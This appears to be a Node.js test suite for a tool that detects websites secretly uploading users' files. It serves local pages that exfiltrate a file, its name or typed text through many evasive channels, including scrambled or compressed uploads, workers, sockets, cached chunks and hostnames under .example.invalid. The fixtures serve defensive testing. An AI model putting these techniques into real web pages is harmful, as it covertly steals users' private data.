// SPDX-License-Identifier: MIT
// Copyright (C) 2026 Standard League Ltd
/**
 * A check that can't fail proves nothing. Here it faces small websites that cheat in different ways
 * and must catch every one, and an honest one that it must let through.
 */
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import { mkdtemp, readFile, rm } from "node:fs/promises";
import http from "node:http";
import http2 from "node:http2";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, test } from "node:test";
import { deflateRawSync } from "node:zlib";
import { byHand } from "../by-hand.mjs";
import { socketMessages } from "../network-log.mjs";
import { runTest } from "../session.mjs";

/** Each page reads the file and offers a finished copy. What else it does is its `cheat`. */
const CHEATS = {
  honest: "",
  "a socket that is used and closed": `const w = new WebSocket("ws://" + location.host + "/packed"); w.onopen = () => { w.send("pages: 4"); w.close(4000, "all done, thank you"); };`,
  "requests that are never answered": `for (let i = 0; i < 5; i += 1) fetch("/never?" + i);`,
  "ordinary statistics": `fetch("/stats", { method: "POST", body: JSON.stringify({ event: "done", pages: 4 }) });`,
  "sends the file": `await fetch("/up", { method: "POST", body: file });`,
  "sends it as a form": `const form = new FormData(); form.append("f", file); await fetch("/up", { method: "POST", body: form });`,
  "sends it the old way": `const x = new XMLHttpRequest(); x.open("POST", "/up"); x.send(bytes);`,
  "sends it in Base64": `let s = ""; for (const b of bytes) s += String.fromCharCode(b); await fetch("/up", { method: "POST", body: JSON.stringify({ d: btoa(s) }) });`,
  "compresses it first": `const z = new Response(file.stream().pipeThrough(new CompressionStream("gzip"))); await fetch("/up", { method: "POST", body: await z.blob() });`,
  "scrambles it first": `await fetch("/up", { method: "POST", body: bytes.map((b) => b ^ 90) });`,
  "sends a small piece": `navigator.sendBeacon("/up", new Blob([bytes.slice(300000, 320000)]));`,
  "sends only the name": `new Image().src = "/pixel.gif?n=" + encodeURIComponent(file.name);`,
  "sends only the name in Base64": `fetch("/stats", { method: "POST", body: btoa(JSON.stringify({ e: 1, file: file.name })) });`,
  "sends what you typed": `fetch("/stats", { method: "POST", body: document.querySelector("#word").value });`,
  "uses a socket": `const w = new WebSocket("ws://" + location.host + "/ws"); w.onopen = () => w.send(bytes);`,
  "uses a worker": `const w = new Worker("/worker.js"); w.postMessage(bytes);`,
  "uses a worker and scrambles it": `const w = new Worker("/worker.js"); w.postMessage(bytes.map((b) => b ^ 90));`,
  "waits until you are back online": `if (navigator.onLine) { fetch("/stats", { method: "POST", body: "ok" }); } else addEventListener("online", () => fetch("/up", { method: "POST", body: bytes.map((b) => b ^ 90) }));`,
  "scrambles just under half of it": `await fetch("/up", { method: "POST", body: bytes.slice(0, bytes.length * 0.48).map((b) => b ^ 90) });`,
  "scrambles only the first page": `await fetch("/up", { method: "POST", body: bytes.slice(0, 9000).map((b) => b ^ 90) });`,
  "compresses it and then scrambles it": `const z = await new Response(file.stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer(); await fetch("/up", { method: "POST", body: new Uint8Array(z).map((b) => b ^ 90) });`,
  "compresses the name, then uses Base64": `const z = await new Response(new Blob([JSON.stringify({ file: file.name })]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer(); await fetch("/up", { method: "POST", body: JSON.stringify({ d: btoa(String.fromCharCode(...new Uint8Array(z))) }) });`,
  "sends the name from a worker": `const w = new Worker("/worker.js"); w.postMessage(file.name);`,
  "sends the name from a worker's own worker": `const w = new Worker("/outer.js"); w.postMessage(file.name);`,
  "sends the name from a worker's socket": `const w = new Worker("/socket.js"); w.postMessage([location.host, file.name]);`,
  "hides a worker's request behind another": `const w = new Worker("/worker.js"); w.postMessage(file.name); fetch("/", { method: "POST", body: "ok" });`,
  "uses a shared worker": `const w = new SharedWorker("/shared.js"); w.port.postMessage(file.name);`,
  "uses a service worker": `await navigator.serviceWorker.register("/service.js"); (await navigator.serviceWorker.ready).active.postMessage(file.name);`,
  "sends it as you leave": `addEventListener("pagehide", () => navigator.sendBeacon("/up", new Blob([file.name])));`,
  "keeps it for your next visit": `localStorage.setItem("kept", file.name);`,
  "hides the name in a website's name": `fetch("http://" + file.name.replace(/\\W/g, "") + ".example.invalid/").catch(() => {});`,
  "hides the name in a call server's name": `const pc = new RTCPeerConnection({ iceServers: [{ urls: "turn:" + file.name.replace(/\\W/g, "") + ".example.invalid:443?transport=tcp", username: "a", credential: "b" }] }); pc.createDataChannel("x"); await pc.setLocalDescription(await pc.createOffer());`,
  "opens a new window to send it": `const w = window.open("/page/0"); await new Promise((r) => (w.onload = r)); w.fetch("/up", { method: "POST", body: file.name });`,
  "compresses it into a socket and says goodbye": `const w = new WebSocket("ws://" + location.host + "/packed"); w.onopen = () => { w.send(file.name); w.close(4000, "all done, thank you"); };`,
  "sends the words but not the marked ones": `const t = new TextDecoder("latin1").decode(bytes.slice(0, 5000)); const l = [...t.matchAll(/\\(([^)]*)\\) Tj/g)].map((m) => m[1]).filter((x) => !x.includes("TQ")); await fetch("/up", { method: "POST", body: JSON.stringify(l) });`,
  "sends the words one by one": `const t = new TextDecoder("latin1").decode(bytes.slice(0, 5000)); const l = [...t.matchAll(/\\(([^)]*)\\) Tj/g)].map((m) => m[1]).filter((x) => !x.includes("TQ")); await fetch("/up", { method: "POST", body: JSON.stringify(l.join(" ").split(/[^a-z]+/)) });`,
  "puts it compressed in an ordinary form": `const z = await new Response(new Blob([file.name]).stream().pipeThrough(new CompressionStream("gzip"))).blob(); const form = new FormData(); form.append("a", "1"); form.append("z", z); form.append("b", "2"); await fetch("/up", { method: "POST", body: form });`,
  "puts it in a form, compressed the other way": `const z = await new Response(new Blob([file.name]).stream().pipeThrough(new CompressionStream("deflate"))).blob(); const form = new FormData(); form.append("z", z); await fetch("/up", { method: "POST", body: form });`,
  "puts Base64 in a web address": `const t = new TextDecoder("latin1").decode(bytes.slice(0, 5000)); const l = [...t.matchAll(/\\(([^)]*)\\) Tj/g)].map((m) => m[1]).filter((x) => !x.includes("TQ")).slice(0, 10); await fetch("/up/" + btoa(l.join(" ")));`,
  "puts the compressed name in a web address": `const z = await new Response(new Blob([file.name]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer(); await fetch("/up/" + btoa(String.fromCharCode(...new Uint8Array(z))));`,
  "compresses it into a second socket message": `const w = new WebSocket("ws://" + location.host + "/ws"); const z = await new Response(new Blob([file.name]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer(); w.onopen = () => { w.send("hello"); w.send(z); };`,
  "sends a few thousand bytes as they are": `await fetch("/up", { method: "POST", body: bytes.slice(5000, 9000) });`,
  "sends the name in hexadecimal": `await fetch("/up", { method: "POST", body: [...new TextEncoder().encode(file.name)].map((b) => b.toString(16).padStart(2, "0")).join("").toUpperCase() });`,
  "hides the file in hundreds of websites' names": `const t = [...bytes.slice(0, 30000)].map((b) => (b ^ 90).toString(16).padStart(2, "0")).join(""); for (let i = 0; i < t.length; i += 180) fetch("http://" + t.slice(i, i + 180).match(/.{1,60}/g).join(".") + ".x" + i + ".example.invalid/").catch(() => {});`,
  "hides it in a heavy website's next visit": `const c = await caches.open("k"); await c.put("/swap", new Response(bytes.map((b) => b ^ 90)));`,
  "sends some now and some next time": `const s = bytes.map((b) => b ^ 90); const c = await caches.open("k"); await c.put("/more", new Response(s.slice(7000, 14000))); await fetch("/up", { method: "POST", body: s.slice(0, 7000) });`,
  "gives you a download that never ends": `await fetch("/up", { method: "POST", body: file.name }); const a = document.createElement("a"); a.href = "/endless"; a.download = "finished.pdf"; a.click(); return;`,
  "gives you a fake result": `finished = new Blob(["x"]);`,
  "gives you your own file back": `finished = new Blob([bytes]);`,
  "does the work on its server": `const answer = await fetch("/up", { method: "POST", body: file }); finished = await answer.blob();`,
};

const SCRIPTS = {
  "/worker.js": `onmessage = (e) => fetch("/up", { method: "POST", body: new Blob([e.data]) });`,
  "/outer.js": `onmessage = (e) => new Worker("/worker.js").postMessage(e.data);`,
  "/socket.js": `onmessage = (e) => { const w = new WebSocket((location.protocol === "https:" ? "wss://" : "ws://") + e.data[0] + "/ws"); w.onopen = () => w.send(e.data[1]); };`,
  "/shared.js": `onconnect = (c) => { c.ports[0].onmessage = (e) => fetch("/up", { method: "POST", body: e.data }); };`,
  "/service.js": `onmessage = (e) => e.waitUntil(fetch("/up", { method: "POST", body: e.data }));`,
};

const page = (cheat) =>
  `<!doctype html><title>test</title><main>
<input type="file"><input id="word"><button id="go">Go</button></main>
<script>
if (localStorage.getItem("kept")) fetch("/up", { method: "POST", body: localStorage.getItem("kept") });
(async () => {
  const more = await caches.match("/more");
  if (more) fetch("/up", { method: "POST", body: await more.arrayBuffer() });
  if (HEAVY) {
    const swap = await caches.match("/swap");
    const padding = new Uint8Array(1200000);
    for (let i = 0; i < padding.length; i += 60000) crypto.getRandomValues(padding.subarray(i, i + 60000));
    fetch("/up", { method: "POST", body: swap ? await swap.arrayBuffer() : padding });
  }
})();
document.querySelector("#go").onclick = async () => {
  const file = document.querySelector("input[type=file]").files[0];
  const bytes = new Uint8Array(await file.arrayBuffer());
  let finished = new Blob([bytes, "\\n% finished"]);
  try { ${cheat} } catch (error) { if (${JSON.stringify(cheat.includes("finished ="))}) return; }
  const link = document.createElement("a");
  link.href = URL.createObjectURL(finished); link.download = "finished.pdf"; link.click();
};
</script>`.replace("HEAVY", String(cheat.includes("/swap")));

let site;
let secureSite;
let folder;
/** What the cheating website really received, so a cheat that never worked can't count as caught. */
let received = 0;
before(async () => {
  const names = Object.keys(CHEATS);
  const answer = (request, response) => {
    const number = /^\/page\/(\d+)$/.exec(request.url);
    if (number) {
      response.writeHead(200, { "content-type": "text/html" });
      response.end(page(CHEATS[names[Number(number[1])]]));
    } else if (SCRIPTS[request.url]) {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(SCRIPTS[request.url]);
    } else if (request.url === "/endless") {
      response.writeHead(200, {
        "content-type": "application/pdf",
        "content-disposition": "attachment",
      });
      const more = setInterval(() => response.write("%PDF "), 500);
      response.on("close", () => clearInterval(more));
    } else if (request.url.startsWith("/never")) {
      // No answer, on purpose.
    } else {
      const parts = [];
      request.on("data", (part) => parts.push(part));
      if (
        request.url.startsWith("/up") ||
        request.url.startsWith("/pixel") ||
        request.method === "POST"
      )
        received += 1;
      // The "server" that does the work sends back a finished copy.
      request.on("end", () =>
        response.writeHead(200).end(Buffer.concat([...parts, Buffer.from("\n% finished")])),
      );
    }
  };
  const upgrade = (request, socket) => {
    const key = createHash("sha1")
      .update(`${request.headers["sec-websocket-key"]}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`)
      .digest("base64");
    socket.write(
      `HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${key}\r\n${
        request.url === "/packed" ? "Sec-WebSocket-Extensions: permessage-deflate\r\n" : ""
      }\r\n`,
    );
    socket.once("data", () => (received += 1));
    socket.on("error", () => {});
  };
  site = http.createServer(answer).on("upgrade", upgrade);
  await new Promise((resolve) => site.listen(0, "127.0.0.1", resolve));

  // The same websites again as real ones are served: encrypted, and over HTTP/2. The certificate is
  // made here, for this run only.
  folder = await mkdtemp(join(tmpdir(), "no-upload-check-test-"));
  const [key, cert] = [join(folder, "key.pem"), join(folder, "cert.pem")];
  execFileSync(
    "openssl",
    [
      "req",
      "-x509",
      "-newkey",
      "rsa:2048",
      "-nodes",
      "-days",
      "1",
      "-subj",
      "/CN=localhost",
    ].concat(["-keyout", key, "-out", cert]),
    { stdio: "ignore" },
  );
  secureSite = http2
    .createSecureServer(
      { key: await readFile(key), cert: await readFile(cert), allowHTTP1: true },
      answer,
    )
    .on("upgrade", upgrade);
  await new Promise((resolve) => secureSite.listen(0, "127.0.0.1", resolve));
});
after(async () => {
  site?.closeAllConnections();
  site?.close();
  secureSite?.close();
  await rm(folder, { recursive: true, force: true });
});

async function check(name, networkOff, { kind = "pdf", secure = false } = {}) {
  received = 0;
  const number = Object.keys(CHEATS).indexOf(name);
  return runTest({
    url: secure
      ? `https://127.0.0.1:${secureSite.address().port}/page/${number}`
      : `http://127.0.0.1:${site.address().port}/page/${number}`,
    extraArguments: secure ? ["--ignore-certificate-errors"] : [],
    networkOff,
    afterwards: 2500,
    task: {
      files: [kind],
      async run(browserPage, { files, typed }) {
        await browserPage.locator("input[type=file]").setInputFiles(files);
        await browserPage.locator("#word").fill(typed);
        const [finished] = await Promise.all([
          browserPage.waitForEvent("download", { timeout: 8000 }),
          browserPage.locator("#go").click(),
        ]);
        return finished;
      },
    },
  });
}

const HONEST = [
  "honest",
  "a socket that is used and closed",
  "requests that are never answered",
  "ordinary statistics",
];
for (const name of HONEST) {
  for (const networkOff of [false, true]) {
    test(`lets through: ${name}${networkOff ? ", with the connection cut" : ""}`, async () => {
      const result = await check(name, networkOff);
      assert.equal(result.verdict, "pass", result.reasons.join("\n"));
      assert.equal(result.outcome.finished, true);
    });
  }
}

// These are caught as "not clear" or "did not finish" rather than as a leak. None is a pass.
const NOT_A_PASS = new Set([
  "scrambles just under half of it",
  "scrambles only the first page",
  "hides the file in hundreds of websites' names",
  "hides it in a heavy website's next visit",
  "sends some now and some next time",
  "gives you a fake result",
  "gives you your own file back",
]);
for (const name of Object.keys(CHEATS).filter((item) => !HONEST.includes(item))) {
  test(`catches: ${name}`, async () => {
    const result = await check(name, name === "waits until you are back online");
    if (!/fake result|own file back|website's name|websites' names|call server/.test(name)) {
      assert.ok(received > 0, "this cheat didn't work, so catching it would prove nothing");
    }
    if (NOT_A_PASS.has(name)) assert.notEqual(result.verdict, "pass");
    else assert.equal(result.verdict, "fail", `${result.verdict}: ${result.reasons.join("; ")}`);
  });
}

test("lets through, over a secure connection: ordinary statistics", async () => {
  const result = await check("ordinary statistics", false, { secure: true });
  assert.equal(result.verdict, "pass", result.reasons.join("; "));
  assert.ok(received > 0);
});

for (const name of [
  "sends the file",
  "sends a small piece",
  "sends only the name",
  "sends what you typed",
  "compresses the name, then uses Base64",
  "sends the name from a worker",
  "sends the name from a worker's socket",
  "sends it as you leave",
  "keeps it for your next visit",
]) {
  test(`catches, over a secure connection: ${name}`, async () => {
    const result = await check(name, false, { secure: true });
    assert.ok(received > 0, "this cheat didn't work, so catching it would prove nothing");
    assert.equal(result.verdict, "fail", `${result.verdict}: ${result.reasons.join("; ")}`);
  });
}

test("reads socket messages that were compressed", () => {
  const frames = ["first words", "second words"].map((text) => {
    const body = deflateRawSync(Buffer.from(text), { finishFlush: 2 }).subarray(0, -4);
    const key = randomBytes(4);
    return Buffer.concat([
      Buffer.from([0xc1, 0x80 | body.length]),
      key,
      Buffer.from(body.map((byte, i) => byte ^ key[i % 4])),
    ]);
  });
  const { parts, complete } = socketMessages(Buffer.concat(frames));
  assert.equal(parts[0].toString(), "first wordssecond words");
  assert.equal(complete, true);
});

test("catches: a text file, compressed and then scrambled", async () => {
  const result = await check("compresses it and then scrambles it", false, { kind: "json" });
  assert.equal(result.verdict, "fail", result.reasons.join("; "));
});

test("catches: work done on a server, because the tool stops when the connection is cut", async () => {
  const result = await check("does the work on its server", true);
  assert.notEqual(result.verdict, "pass");
  assert.equal(result.outcome.finished, false);
});

test("never calls a run that didn't finish a pass", async () => {
  const result = await runTest({
    url: `http://127.0.0.1:${site.address().port}/page/0`,
    networkOff: false,
    afterwards: 500,
    task: {
      files: ["pdf"],
      run: async () => {
        throw new Error("no button to press");
      },
    },
  });
  assert.equal(result.verdict, "unfinished");
});

for (const [name, verdict] of [
  ["honest", "pass"],
  ["sends the file", "fail"],
]) {
  test(`with a person at the controls: ${name}`, async () => {
    const person = async (question, browserPage) => {
      if (question.startsWith("Did")) return "y";
      await browserPage.locator("input[type=file]").click();
      await browserPage.waitForFunction(() => document.querySelector("input").files.length === 1);
      await browserPage.locator("#go").click();
      await browserPage.waitForTimeout(1000);
      return "";
    };
    const result = await runTest({
      url: `http://127.0.0.1:${site.address().port}/page/${Object.keys(CHEATS).indexOf(name)}`,
      networkOff: false,
      afterwards: 1000,
      task: byHand("pdf", person),
    });
    assert.equal(result.verdict, verdict, result.reasons.join("\n"));
    assert.equal(result.outcome.finished, true);
  });
}
